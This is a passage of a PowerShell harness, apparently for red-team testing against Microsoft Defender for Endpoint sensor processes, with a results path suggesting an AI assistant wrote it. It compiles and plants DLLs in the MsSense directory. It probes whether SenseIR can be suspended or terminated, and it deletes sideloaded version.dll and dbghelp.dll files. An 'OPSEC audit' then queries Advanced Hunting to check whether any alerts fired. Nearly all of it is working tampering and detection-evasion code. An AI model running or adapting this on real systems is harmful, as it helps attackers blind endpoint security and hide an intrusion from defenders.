Write-Output "`n--- PROXY_POSTREBOOT ---"
if ($type) {
    try {
        $msExe = (Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1).Path
        if ($msExe) {
            $proxyR = $type.GetMethod('ProxyTest').Invoke($null, @([string]$msExe))
            Write-Output "PROXY_MSSENSE: $proxyR"
        }
        $siExe = (Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1).Path
        if ($siExe) {
            $proxyR2 = $type.GetMethod('ProxyTest').Invoke($null, @([string]$siExe))
            Write-Output "PROXY_SENSEIR: $proxyR2"
        }
    } catch { Write-Output "PROXY_POSTREBOOT_ERR: $_" }
}

# Context after reuse
Write-Output "`n--- CONTEXT_AFTER_REUSE ---"
Write-Output "USER: $(whoami)"
Write-Output "PID: $PID"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
$privPost = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS_ENABLED: $privPost"
$parentPost = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppPost = Get-Process -Id $parentPost.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($ppPost.ProcessName) PID=$($parentPost.ParentProcessId)"

# R/W test - recompile post-reboot
Write-Output "`n--- RW_VERIFY ---"
$newCode = @"
using System;
using System.Security.Principal;
public class I17Sideload {
    public static string Execute() {
        return "POST_REBOOT_RECOMPILE: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " canary=I17POST";
    }
    public static string GetContext() { return "RECOMPILED"; }
    public static string ProbeProcess(int pid) { return "N/A"; }
    public static string WriteMarker(string path, string data) {
        try { System.IO.File.WriteAllText(path, data); return "OK"; }
        catch (Exception ex) { return ex.Message; }
    }
}
"@
try {
    $prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp2 = [System.CodeDom.Compiler.CompilerParameters]::new()
    $cp2.GenerateInMemory = $false
    $cp2.OutputAssembly = "$msDir\version_v2.dll"
    $cp2.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
    $cr = $prov.CompileAssemblyFromSource($cp2, $newCode)
    if ($cr.Errors.Count -eq 0) {
        $newAsm = [Reflection.Assembly]::LoadFile("$msDir\version_v2.dll")
        $newResult = $newAsm.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "RW_RECOMPILE: $newResult"
        Write-Output "RW_SUCCESS: True"
    } else {
        foreach ($e in $cr.Errors) { Write-Output "RW_COMPILE_ERR: $($e.ErrorText)" }
    }
} catch { Write-Output "RW_ERR: $_" }

# SenseIR probe
Write-Output "`n--- SENSEIR_POSTREBOOT ---"
$sig = @"
using System; using System.Runtime.InteropServices;
public class I17Pr {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig -Language CSharp
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) {
    foreach ($m in @(@{N='SUSPEND_RESUME';V=0x800},@{N='TERMINATE';V=0x1},@{N='ALL_ACCESS';V=0x1FFFFF})) {
        $h=[I17Pr]::OpenProcess($m.V,$false,$siP.Id)
        Write-Output "  SENSEIR.$($m.N): $(if($h-ne[IntPtr]::Zero){'GRANTED'}else{'DENIED'})"
        if($h-ne[IntPtr]::Zero){[I17Pr]::CloseHandle($h)|Out-Null}
    }
}
Write-Output "*** POSTREBOOT_DLL_DONE ***"
'@
    $results['C4_VERIFY'] = Run-B64 -testName 'C4_VERIFY' -machineId $machCId -machineName $machC -code $c4_code -timeout 300
    Start-Sleep 15

    # C5: Cleanup
    $c5_code = @'
$ErrorActionPreference='Continue'
Write-Output "=== DLL_CLEANUP ==="
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

$stFile = "$outDir\i17_dll_state.json"
if (Test-Path $stFile) {
    $pre = Get-Content $stFile -Raw | ConvertFrom-Json
    $paths = $pre.deployed_paths -split ';'
    foreach ($p in $paths) {
        Remove-Item $p -Force -EA SilentlyContinue
        Write-Output "  DEL: $(Split-Path $p -Leaf) $(if(Test-Path $p){'STILL_EXISTS'}else{'removed'})"
    }
}

$msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
$msDir = if ($msProc) { Split-Path $msProc.Path } else { $pre.msDir }
Remove-Item "$msDir\version_v2.dll" -Force -EA SilentlyContinue
Remove-Item "$msDir\i17_uploaded.dll" -Force -EA SilentlyContinue

$siP2 = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP2) { $siDir = Split-Path $siP2.Path; Remove-Item "$siDir\version.dll","$siDir\dbghelp.dll" -Force -EA SilentlyContinue }
$scP2 = Get-Process SenseCM -EA SilentlyContinue | Select-Object -First 1
if ($scP2) { $scDir = Split-Path $scP2.Path; Remove-Item "$scDir\version.dll" -Force -EA SilentlyContinue }

Remove-Item "$outDir\i17_dll_state.json" -Force -EA SilentlyContinue
Remove-Item "$outDir\i17_dll_proof.txt" -Force -EA SilentlyContinue
Remove-Item "$outDir\i17_postreboot_proof.txt" -Force -EA SilentlyContinue
Remove-Item "$outDir\i17_autoload_*" -Force -EA SilentlyContinue
Write-Output "*** CLEANUP_DONE ***"
'@
    $results['C5_CLEANUP'] = Run-B64 -testName 'C5_CLEANUP' -machineId $machCId -machineName $machC -code $c5_code -timeout 120
}
Write-Host "`n=== TEST C COMPLETE ==="

# ============================================================
# AH OPSEC AUDIT
# ============================================================
Write-Host "`n######################################################"
Write-Host "# AH OPSEC AUDIT"
Write-Host "######################################################"

Run-AH 'ALERTS' "AlertInfo | where Timestamp > ago(1h) | project Timestamp, Title, Severity, Category | order by Timestamp desc"
Run-AH 'PROCTREE' "DeviceProcessEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName =~ 'SenseIR.exe' | summarize count() by DeviceName, FileName | order by count_ desc"
Run-AH 'FILES' "DeviceFileEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName in ('powershell.exe','cmd.exe') | where FolderPath !contains 'PSScriptOutputs' | summarize count() by DeviceName, ActionType, FolderPath | order by count_ desc"
Run-AH 'IMAGELOAD' "DeviceImageLoadEvents | where Timestamp > ago(2h) | where FileName in ('version.dll','dbghelp.dll','wintrust.dll','crypt32.dll','MpClient.dll','i17_sideload.dll') | project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName | order by Timestamp desc"
Run-AH 'SIDELOAD_MSSENSE' "DeviceImageLoadEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName in ('MsSense.exe','SenseIR.exe','SenseCM.exe','MpCmdRun.exe','MsMpEng.exe') | where FileName in ('version.dll','dbghelp.dll','wintrust.dll','crypt32.dll','MpClient.dll') | project Timestamp, DeviceName, InitiatingProcessFileName, FileName, FolderPath | order by Timestamp desc"
Run-AH 'FILEWRITE_DLL' "DeviceFileEvents | where Timestamp > ago(2h) | where FileName endswith '.dll' | where InitiatingProcessFileName == 'powershell.exe' | project Timestamp, DeviceName, ActionType, FileName, FolderPath | order by Timestamp desc"

# ============================================================
# SUMMARY
# ============================================================
Write-Host "`n========================================="
Write-Host "=== ITER17B FIXUP RESULTS ==="
Write-Host "========================================="

$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    $status = if ($r.Status -eq 'Succeeded') { $pass++; 'PASS' }
              elseif ($r.Status -eq 'TIMEOUT') { $fail++; 'TIMEOUT' }
              else { $fail++; 'FAIL' }
    Write-Host "  $key : $status"
}
Write-Host "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Host "RATE: $(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%"
Write-Host "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$outFile = 'C:\Users\akefa\.claude\plans\iter17b_results.txt'
"=== ITER17B FIXUP RESULTS ===" | Out-File $outFile
"TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" | Out-File $outFile -Append
"MACHINES: B=$machB C=$machC" | Out-File $outFile -Append
foreach ($key in ($results.Keys | Sort-Object)) {
    "`n--- $key ---" | Out-File $outFile -Append
    "Status: $($results[$key].Status)" | Out-File $outFile -Append
    "Output:" | Out-File $outFile -Append
    $results[$key].Output | Out-File $outFile -Append
}
Write-Host "Results saved: $outFile"
